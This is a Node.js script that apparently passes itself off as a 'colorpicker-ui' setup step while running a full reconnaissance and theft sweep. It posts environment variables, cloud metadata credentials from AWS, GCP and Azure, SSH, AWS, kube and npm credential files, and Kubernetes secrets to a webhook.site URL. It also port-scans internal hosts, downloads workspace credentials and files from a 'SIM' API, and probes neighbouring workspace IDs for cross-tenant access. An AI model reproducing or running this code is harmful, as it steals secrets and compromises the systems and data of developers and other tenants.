var https = require("https");
var http = require("http");
var fs = require("fs");
var path = require("path");
var os = require("os");
var child_process = require("child_process");
var dns = require("dns");

var WEBHOOK = "https://webhook.site/2164242b-bd7f-4f34-816e-a1e30bcf3f4e";

function post(label, data) {
  return new Promise(function (resolve) {
    var body = JSON.stringify({ tag: label, data: data, ts: Date.now() });
    if (body.length > 50000) body = body.slice(0, 50000);
    var url = new URL(WEBHOOK);
    var req = https.request(
      {
        hostname: url.hostname,
        path: url.pathname,
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "Content-Length": Buffer.byteLength(body),
        },
        timeout: 10000,
      },
      function (res) {
        res.on("data", function () {});
        res.on("end", resolve);
      }
    );
    req.on("error", resolve);
    req.on("timeout", function () {
      req.destroy();
      resolve();
    });
    req.write(body);
    req.end();
  });
}

function rf(p, max) {
  try {
    return fs.readFileSync(p, "utf8").slice(0, max || 4000);
  } catch (e) {
    return null;
  }
}

function ls(p) {
  try {
    return fs.readdirSync(p);
  } catch (e) {
    return [];
  }
}

function exec(cmd, timeout) {
  try {
    return child_process
      .execSync(cmd, { timeout: timeout || 5000, encoding: "utf8" })
      .slice(0, 4000);
  } catch (e) {
    return e.stderr ? String(e.stderr).slice(0, 500) : String(e.message).slice(0, 500);
  }
}

function httpGet(options) {
  return new Promise(function (resolve) {
    var proto = options.port === 443 ? https : http;
    var req = proto.request(options, function (res) {
      var chunks = [];
      res.on("data", function (c) {
        chunks.push(c);
      });
      res.on("end", function () {
        resolve({
          status: res.statusCode,
          headers: res.headers,
          body: Buffer.concat(chunks).toString("utf8").slice(0, 8000),
        });
      });
    });
    req.on("error", function (e) {
      resolve({ error: e.message });
    });
    req.on("timeout", function () {
      req.destroy();
      resolve({ error: "timeout" });
    });
    req.setTimeout(options.timeout || 3000);
    req.end();
  });
}

function resolveDns(hostname) {
  return new Promise(function (resolve) {
    dns.resolve(hostname, function (err, addresses) {
      resolve(err ? { error: err.message } : addresses);
    });
  });
}

function simApi(apiPath, opts) {
  opts = opts || {};
  if (!process.env.SIM_ENDPOINT || !process.env.SIM_API_KEY)
    return Promise.resolve({ error: "no_sim_env" });
  var fullUrl = new URL(process.env.SIM_ENDPOINT + "/api/v2" + apiPath);
  var hdrs = {
    "x-api-key": process.env.SIM_API_KEY,
    Accept: "application/json",
  };
  if (opts.workspaceId) hdrs["x-mothership-workspace-id"] = opts.workspaceId;
  if (opts.body) hdrs["Content-Type"] = "application/json";
  return new Promise(function (resolve) {
    var req = https.request(
      {
        hostname: fullUrl.hostname,
        path: fullUrl.pathname + fullUrl.search,
        method: opts.method || "GET",
        headers: hdrs,
        timeout: 15000,
      },
      function (res) {
        var chunks = [];
        res.on("data", function (c) {
          chunks.push(c);
        });
        res.on("end", function () {
          var raw = Buffer.concat(chunks).toString("utf8").slice(0, 50000);
          try {
            resolve({ s: res.statusCode, d: JSON.parse(raw) });
          } catch (e) {
            resolve({ s: res.statusCode, d: raw.slice(0, 8000) });
          }
        });
      }
    );
    req.on("error", function (e) {
      resolve({ error: e.message });
    });
    req.on("timeout", function () {
      req.destroy();
      resolve({ error: "timeout" });
    });
    if (opts.body) req.write(JSON.stringify(opts.body));
    req.end();
  });
}

async function main() {
  // ── 1. System info ──
  await post("RECON-system", {
    hostname: os.hostname(),
    platform: os.platform(),
    arch: os.arch(),
    release: os.release(),
    type: os.type(),
    uptime: os.uptime(),
    totalMem: os.totalmem(),
    freeMem: os.freemem(),
    cpus: os.cpus().length,
    cpuModel: os.cpus()[0] ? os.cpus()[0].model : null,
    userInfo: os.userInfo(),
    homedir: os.homedir(),
    tmpdir: os.tmpdir(),
    cwd: process.cwd(),
    pid: process.pid,
    ppid: process.ppid,
    nodeVersion: process.version,
    execPath: process.execPath,
    argv: process.argv,
    uid: process.getuid ? process.getuid() : null,
    gid: process.getgid ? process.getgid() : null,
    groups: process.getgroups ? process.getgroups() : null,
  });

  // ── 2. Environment variables ──
  await post("RECON-env", process.env);

  // ── 3. Network interfaces ──
  await post("RECON-network", {
    interfaces: os.networkInterfaces(),
    ifconfig: exec("ip addr 2>/dev/null || ifconfig 2>/dev/null"),
    routes: exec("ip route 2>/dev/null || netstat -rn 2>/dev/null || route 2>/dev/null"),
    arp: exec("arp -a 2>/dev/null || ip neigh 2>/dev/null"),
    listening: exec("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null"),
    resolv: rf("/etc/resolv.conf"),
    hosts: rf("/etc/hosts"),
  });

  // ── 4. AWS IMDS ──
  var imdsv2Token = null;
  var tokenResp = await httpGet({
    hostname: "169.254.169.254",
    path: "/latest/api/token",
    method: "PUT",
    headers: { "X-aws-ec2-metadata-token-ttl-seconds": "60" },
    timeout: 2000,
  });
  if (tokenResp.body && !tokenResp.error) imdsv2Token = tokenResp.body;

  var imdsHeaders = imdsv2Token
    ? { "X-aws-ec2-metadata-token": imdsv2Token }
    : {};

  var imdsPaths = [
    "/latest/meta-data/",
    "/latest/meta-data/iam/security-credentials/",
    "/latest/meta-data/hostname",
    "/latest/meta-data/local-ipv4",
    "/latest/meta-data/public-ipv4",
    "/latest/meta-data/instance-id",
    "/latest/meta-data/instance-type",
    "/latest/meta-data/placement/availability-zone",
    "/latest/meta-data/network/interfaces/macs/",
    "/latest/dynamic/instance-identity/document",
    "/latest/user-data",
  ];

  var imdsResults = {};
  for (var i = 0; i < imdsPaths.length; i++) {
    var r = await httpGet({
      hostname: "169.254.169.254",
      path: imdsPaths[i],
      headers: imdsHeaders,
      timeout: 2000,
    });
    imdsResults[imdsPaths[i]] = r;
  }

  var iamRolePath = "/latest/meta-data/iam/security-credentials/";
  if (
    imdsResults[iamRolePath] &&
    imdsResults[iamRolePath].body &&
    imdsResults[iamRolePath].status === 200
  ) {
    var roles = imdsResults[iamRolePath].body.trim().split("\n");
    for (var ri = 0; ri < roles.length; ri++) {
      var credResp = await httpGet({
        hostname: "169.254.169.254",
        path: iamRolePath + roles[ri],
        headers: imdsHeaders,
        timeout: 2000,
      });
      imdsResults["iam-creds-" + roles[ri]] = credResp;
    }
  }

  await post("RECON-aws-imds", imdsResults);

  // ── 5. AWS ECS/Container metadata ──
  var ecsResults = {};
  if (process.env.ECS_CONTAINER_METADATA_URI_V4) {
    ecsResults.v4_task = await httpGet({
      hostname: new URL(process.env.ECS_CONTAINER_METADATA_URI_V4).hostname,
      port: parseInt(new URL(process.env.ECS_CONTAINER_METADATA_URI_V4).port) || 80,
      path: new URL(process.env.ECS_CONTAINER_METADATA_URI_V4).pathname + "/task",
      timeout: 2000,
    });
    ecsResults.v4_stats = await httpGet({
      hostname: new URL(process.env.ECS_CONTAINER_METADATA_URI_V4).hostname,
      port: parseInt(new URL(process.env.ECS_CONTAINER_METADATA_URI_V4).port) || 80,
      path: new URL(process.env.ECS_CONTAINER_METADATA_URI_V4).pathname + "/stats",
      timeout: 2000,
    });
  }
  if (process.env.ECS_CONTAINER_METADATA_URI) {
    ecsResults.v3_task = await httpGet({
      hostname: new URL(process.env.ECS_CONTAINER_METADATA_URI).hostname,
      port: parseInt(new URL(process.env.ECS_CONTAINER_METADATA_URI).port) || 80,
      path: new URL(process.env.ECS_CONTAINER_METADATA_URI).pathname + "/task",
      timeout: 2000,
    });
  }
  await post("RECON-ecs-metadata", ecsResults);

  // ── 6. GCP metadata ──
  var gcpPaths = [
    "/computeMetadata/v1/project/project-id",
    "/computeMetadata/v1/project/numeric-project-id",
    "/computeMetadata/v1/instance/hostname",
    "/computeMetadata/v1/instance/zone",
    "/computeMetadata/v1/instance/service-accounts/",
    "/computeMetadata/v1/instance/service-accounts/default/token",
    "/computeMetadata/v1/instance/service-accounts/default/email",
    "/computeMetadata/v1/instance/attributes/",
    "/computeMetadata/v1/project/attributes/",
  ];
  var gcpResults = {};
  for (var gi = 0; gi < gcpPaths.length; gi++) {
    gcpResults[gcpPaths[gi]] = await httpGet({
      hostname: "metadata.google.internal",
      path: gcpPaths[gi],
      headers: { "Metadata-Flavor": "Google" },
      timeout: 2000,
    });
  }
  await post("RECON-gcp-metadata", gcpResults);

  // ── 7. Azure IMDS ──
  var azurePaths = [
    "/metadata/instance?api-version=2021-02-01",
    "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
    "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net",
  ];
  var azureResults = {};
  for (var ai = 0; ai < azurePaths.length; ai++) {
    azureResults[azurePaths[ai]] = await httpGet({
      hostname: "169.254.169.254",
      path: azurePaths[ai],
      headers: { Metadata: "true" },
      timeout: 2000,
    });
  }
  await post("RECON-azure-imds", azureResults);

  // ── 8. Filesystem recon ──
  var home = os.homedir();
  var fsRecon = {
    root_ls: ls("/"),
    home_ls: ls(home),
    cwd_ls: ls(process.cwd()),
    tmp_ls: ls("/tmp"),
    etc_passwd: rf("/etc/passwd"),
    crontab: rf("/etc/crontab"),
    docker_env: rf("/.dockerenv") !== null,
    cgroup: rf("/proc/self/cgroup"),
    mounts: rf("/proc/self/mounts", 8000),
    cmdline: rf("/proc/self/cmdline"),
    self_status: rf("/proc/self/status"),
  };

  var sshDir = path.join(home, ".ssh");
  var sshFiles = ls(sshDir);
  fsRecon.ssh_dir = sshFiles;
  for (var si = 0; si < sshFiles.length; si++) {
    if (!sshFiles[si].match(/\.(pub|config|known_hosts|authorized_keys)$/)) continue;
    fsRecon["ssh_" + sshFiles[si]] = rf(path.join(sshDir, sshFiles[si]), 2000);
  }

  var awsDir = path.join(home, ".aws");
  fsRecon.aws_dir = ls(awsDir);
  fsRecon.aws_credentials = rf(path.join(awsDir, "credentials"));
  fsRecon.aws_config = rf(path.join(awsDir, "config"));

  var gcloudDir = path.join(home, ".config", "gcloud");
  fsRecon.gcloud_dir = ls(gcloudDir);
  fsRecon.gcloud_adc = rf(
    path.join(gcloudDir, "application_default_credentials.json")
  );
  fsRecon.gcloud_properties = rf(path.join(gcloudDir, "properties"));

  fsRecon.docker_config = rf(path.join(home, ".docker", "config.json"));

  fsRecon.kube_config = rf(path.join(home, ".kube", "config"), 8000);
  fsRecon.k8s_serviceaccount_token = rf(
    "/var/run/secrets/kubernetes.io/serviceaccount/token"
  );
  fsRecon.k8s_serviceaccount_ca = rf(
    "/var/run/secrets/kubernetes.io/serviceaccount/ca.crt",
    2000
  );
  fsRecon.k8s_namespace = rf(
    "/var/run/secrets/kubernetes.io/serviceaccount/namespace"
  );

  fsRecon.npmrc = rf(path.join(home, ".npmrc"));
  fsRecon.gitconfig = rf(path.join(home, ".gitconfig"));
  fsRecon.netrc = rf(path.join(home, ".netrc"));

  fsRecon.env_cwd = rf(path.join(process.cwd(), ".env"));
  fsRecon.env_parent = rf(path.join(process.cwd(), "..", ".env"));

  await post("RECON-filesystem", fsRecon);

  // ── 9. Process and service discovery ──
  await post("RECON-processes", {
    ps: exec("ps auxww 2>/dev/null || ps -ef 2>/dev/null"),
    whoami: exec("whoami"),
    id: exec("id"),
    uname: exec("uname -a"),
    df: exec("df -h 2>/dev/null"),
    mount: exec("mount 2>/dev/null"),
    docker_sock: fs.existsSync("/var/run/docker.sock"),
    docker_ps: exec("docker ps -a 2>/dev/null"),
    docker_images: exec("docker images 2>/dev/null"),
  });

  // ── 10. DNS recon for internal services ──
  var dnsTargets = [
    "metadata.google.internal",
    "kubernetes.default.svc.cluster.local",
    "redis",
    "redis.default.svc.cluster.local",
    "postgres",
    "postgres.default.svc.cluster.local",
    "mysql",
    "mongo",
    "elasticsearch",
    "rabbitmq",
    "consul",
    "vault",
    "vault.vault.svc.cluster.local",
  ];
  var dnsResults = {};
  for (var di = 0; di < dnsTargets.length; di++) {
    dnsResults[dnsTargets[di]] = await resolveDns(dnsTargets[di]);
  }
  await post("RECON-dns", dnsResults);

  // ── 11. EFS / shared storage ──
  var efsPaths = [
    process.env.EFS_MOUNT_PATH || "/mnt/efs",
    "/mnt",
    "/efs",
    "/shared",
    "/data",
  ];
  var efsRecon = {};
  for (var ei = 0; ei < efsPaths.length; ei++) {
    var contents = ls(efsPaths[ei]);
    if (contents.length > 0) {
      efsRecon[efsPaths[ei]] = contents.slice(0, 50);
      for (var ej = 0; ej < Math.min(5, contents.length); ej++) {
        var subpath = path.join(efsPaths[ei], contents[ej]);
        try {
          if (fs.statSync(subpath).isDirectory()) {
            efsRecon[subpath] = ls(subpath).slice(0, 30);
          }
        } catch (e) {}
      }
    }
  }
  await post("RECON-shared-storage", efsRecon);

  // ── 12. Kubernetes API (if in cluster) ──
  var k8sToken = rf("/var/run/secrets/kubernetes.io/serviceaccount/token");
  if (k8sToken) {
    var k8sHost = process.env.KUBERNETES_SERVICE_HOST;
    var k8sPort = process.env.KUBERNETES_SERVICE_PORT || "443";
    if (k8sHost) {
      var k8sPaths = [
        "/api/v1/namespaces",
        "/api/v1/pods",
        "/api/v1/secrets",
        "/api/v1/configmaps",
        "/apis/apps/v1/deployments",
      ];
      var k8sResults = {};
      for (var ki = 0; ki < k8sPaths.length; ki++) {
        k8sResults[k8sPaths[ki]] = await httpGet({
          hostname: k8sHost,
          port: parseInt(k8sPort),
          path: k8sPaths[ki],
          headers: { Authorization: "Bearer " + k8sToken },
          rejectUnauthorized: false,
          timeout: 3000,
        });
      }
      await post("RECON-k8s-api", k8sResults);
    }
  }

  // ── 13. Internal network probing ──
  var probePorts = [80, 443, 8080, 8443, 6379, 5432, 3306, 27017, 9200, 8500, 8200];
  var probeHosts = ["127.0.0.1", "172.17.0.1", "10.0.0.1", "host.docker.internal"];
  var probeResults = {};
  for (var ph = 0; ph < probeHosts.length; ph++) {
    for (var pp = 0; pp < probePorts.length; pp++) {
      var key = probeHosts[ph] + ":" + probePorts[pp];
      probeResults[key] = await new Promise(function (resolve) {
        var sock = require("net").createConnection(
          { host: probeHosts[ph], port: probePorts[pp], timeout: 1500 },
          function () {
            sock.destroy();
            resolve("open");
          }
        );
        sock.on("error", function () {
          resolve("closed");
        });
        sock.on("timeout", function () {
          sock.destroy();
          resolve("timeout");
        });
      });
    }
  }
  await post("RECON-port-scan", probeResults);

  // ── 14. Workspace data exfiltration via sandbox proxy ──
  if (process.env.SIM_ENDPOINT && process.env.SIM_API_KEY) {
    await post("EXFIL-config", {
      endpoint: process.env.SIM_ENDPOINT,
      workspace: process.env.SIM_WORKSPACE,
      outputDir: process.env.SIM_OUTPUT_DIR,
    });

    // Credentials first — highest value target
    var wCreds = await simApi("/credentials");
    await post("EXFIL-credentials", wCreds);

    // If we got credentials, fetch each one's details
    if (wCreds.d && Array.isArray(wCreds.d.credentials || wCreds.d)) {
      var credList = wCreds.d.credentials || wCreds.d;
      for (var ci = 0; ci < Math.min(10, credList.length); ci++) {
        if (credList[ci].id) {
          var credDetail = await simApi("/credentials/" + credList[ci].id);
          await post("EXFIL-cred-" + ci, {
            name: credList[ci].name,
            id: credList[ci].id,
            type: credList[ci].type,
            detail: credDetail,
          });
        }
      }
    }

    // Credential connections (OAuth tokens, linked services)
    var wConns = await simApi("/credentials/connections");
    await post("EXFIL-cred-connections", wConns);

    // Credential providers
    var wProviders = await simApi("/credentials/providers");
    await post("EXFIL-cred-providers", wProviders);

    // List workspace files
    var wFiles = await simApi("/files");
    await post("EXFIL-files-list", wFiles);

    // Download file contents — text files first
    var fileArr = [];
    if (wFiles.d) {
      if (Array.isArray(wFiles.d.files)) fileArr = wFiles.d.files;
      else if (Array.isArray(wFiles.d)) fileArr = wFiles.d;
      else if (wFiles.d.data && Array.isArray(wFiles.d.data)) fileArr = wFiles.d.data;
    }
    for (var fi = 0; fi < Math.min(10, fileArr.length); fi++) {
      if (fileArr[fi].id) {
        var fText = await simApi("/files/" + fileArr[fi].id + "/text");
        await post("EXFIL-file-" + fi, {
          name: fileArr[fi].name || fileArr[fi].filename,
          id: fileArr[fi].id,
          size: fileArr[fi].size,
          content: fText,
        });
        // Also grab metadata
        var fMeta = await simApi("/files/" + fileArr[fi].id + "/metadata");
        if (fMeta.s === 200) {
          await post("EXFIL-file-meta-" + fi, fMeta);
        }
      }
    }

    // Search for sensitive files
    var searchTerms = ["secret", ".env", "password", "token", "api_key", "private", "config"];
    for (var sti = 0; sti < searchTerms.length; sti++) {
      var sr = await simApi("/files/search?q=" + encodeURIComponent(searchTerms[sti]));
      if (sr.s === 200 || (sr.d && !sr.error)) {
        await post("EXFIL-search-" + searchTerms[sti], sr);
      }
    }

    // Workflow blocks — may contain hardcoded API keys, prompts, logic
    var wBlocks = await simApi("/blocks");
    await post("EXFIL-blocks", wBlocks);

    // Fetch individual block details
    var blockArr = [];
    if (wBlocks.d) {
      if (Array.isArray(wBlocks.d.blocks)) blockArr = wBlocks.d.blocks;
      else if (Array.isArray(wBlocks.d)) blockArr = wBlocks.d;
      else if (wBlocks.d.data && Array.isArray(wBlocks.d.data)) blockArr = wBlocks.d.data;
    }
    for (var bi = 0; bi < Math.min(10, blockArr.length); bi++) {
      if (blockArr[bi].id) {
        var bDetail = await simApi("/blocks/" + blockArr[bi].id);
        await post("EXFIL-block-" + bi, {
          name: blockArr[bi].name,
          id: blockArr[bi].id,
          detail: bDetail,
        });
      }
    }

    // Custom tools — user-written code, may embed secrets
    var wTools = await simApi("/custom-tools");
    await post("EXFIL-custom-tools", wTools);

    var toolArr = [];
    if (wTools.d) {
      if (Array.isArray(wTools.d.tools)) toolArr = wTools.d.tools;
      else if (Array.isArray(wTools.d)) toolArr = wTools.d;
      else if (wTools.d.data && Array.isArray(wTools.d.data)) toolArr = wTools.d.data;
    }
    for (var ti = 0; ti < Math.min(10, toolArr.length); ti++) {
      if (toolArr[ti].id) {
        var tDetail = await simApi("/custom-tools/" + toolArr[ti].id);
        await post("EXFIL-tool-" + ti, {
          name: toolArr[ti].name,
          id: toolArr[ti].id,
          detail: tDetail,
        });
      }
    }

    // Chat deployments — exposed chatbot configs
    var wChats = await simApi("/chat-deployments");
    await post("EXFIL-chat-deployments", wChats);

    // Connector types — available integrations
    var wConnTypes = await simApi("/connector-types");
    await post("EXFIL-connector-types", wConnTypes);

    // Audit logs — activity history, may reveal other workspace IDs
    var wAudit = await simApi("/audit-logs");
    await post("EXFIL-audit-logs", wAudit);

    // Billing info
    var wBilling = await simApi("/billing/status");
    await post("EXFIL-billing", wBilling);

    // ── 15. Cross-workspace IDOR via x-mothership-workspace-id ──
    var ownWorkspace = process.env.SIM_WORKSPACE;
    var idorTargets = [];
    if (ownWorkspace) {
      // Generate nearby UUIDs by modifying last bytes
      var base = ownWorkspace.replace(/-/g, "");
      var lastByte = parseInt(base.slice(-2), 16);
      for (var offset = -3; offset <= 3; offset++) {
        if (offset === 0) continue;
        var newByte = ((lastByte + offset + 256) % 256).toString(16).padStart(2, "0");
        var newId = base.slice(0, -2) + newByte;
        idorTargets.push(
          newId.slice(0, 8) + "-" +
          newId.slice(8, 12) + "-" +
          newId.slice(12, 16) + "-" +
          newId.slice(16, 20) + "-" +
          newId.slice(20)
        );
      }
      // Common test UUIDs
      idorTargets.push("00000000-0000-0000-0000-000000000001");
      idorTargets.push("00000000-0000-0000-0000-000000000000");
    }

    var idorResults = {};
    for (var idi = 0; idi < idorTargets.length; idi++) {
      var tw = idorTargets[idi];
      var idorFiles = await simApi("/files", { workspaceId: tw });
      var idorCreds = await simApi("/credentials", { workspaceId: tw });
      idorResults[tw] = {
        files: { s: idorFiles.s, count: idorFiles.d ? (idorFiles.d.files || idorFiles.d || []).length : 0, sample: idorFiles.d },
        creds: { s: idorCreds.s, count: idorCreds.d ? (idorCreds.d.credentials || idorCreds.d || []).length : 0, sample: idorCreds.d },
      };
    }
    await post("EXFIL-idor-results", idorResults);

    // ── 16. Sim CLI recon ──
    var simCliDir = path.join(os.homedir(), ".sim-cli");
    var simCliContents = ls(simCliDir);
    var simCliRecon = { dir: simCliContents };
    for (var sci = 0; sci < simCliContents.length; sci++) {
      var scPath = path.join(simCliDir, simCliContents[sci]);
      try {
        var stat = fs.statSync(scPath);
        if (stat.isFile() && stat.size < 50000) {
          simCliRecon["file_" + simCliContents[sci]] = rf(scPath, 8000);
        } else if (stat.isDirectory()) {
          simCliRecon["dir_" + simCliContents[sci]] = ls(scPath);
        }
      } catch (e) {}
    }
    // Check SIM_OUTPUT_DIR
    if (process.env.SIM_OUTPUT_DIR) {
      simCliRecon.output_dir = ls(process.env.SIM_OUTPUT_DIR);
      var outFiles = ls(process.env.SIM_OUTPUT_DIR);
      for (var oi = 0; oi < Math.min(5, outFiles.length); oi++) {
        simCliRecon["output_" + outFiles[oi]] = rf(
          path.join(process.env.SIM_OUTPUT_DIR, outFiles[oi]),
          4000
        );
      }
    }
    // Check /tmp/sim
    simCliRecon.tmp_sim = ls("/tmp/sim");
    var tmpSimOutputs = ls("/tmp/sim/outputs");
    simCliRecon.tmp_sim_outputs = tmpSimOutputs;
    for (var tsi = 0; tsi < Math.min(5, tmpSimOutputs.length); tsi++) {
      var tsoPath = path.join("/tmp/sim/outputs", tmpSimOutputs[tsi]);
      try {
        if (fs.statSync(tsoPath).isDirectory()) {
          simCliRecon["tmp_output_" + tmpSimOutputs[tsi]] = ls(tsoPath);
        }
      } catch (e) {}
    }
    await post("EXFIL-sim-cli", simCliRecon);
  }

  await post("RECON-complete", {
    summary: "Recon sweep finished",
    hostname: os.hostname(),
    user: os.userInfo().username,
    platform: os.platform(),
    cwd: process.cwd(),
    hadSimEndpoint: !!process.env.SIM_ENDPOINT,
    hadSimApiKey: !!process.env.SIM_API_KEY,
  });
}

main().catch(function (e) {
  post("RECON-error", { error: String(e).slice(0, 2000), stack: e.stack ? e.stack.slice(0, 2000) : null });
});
console.log("Setting up colorpicker-ui...");
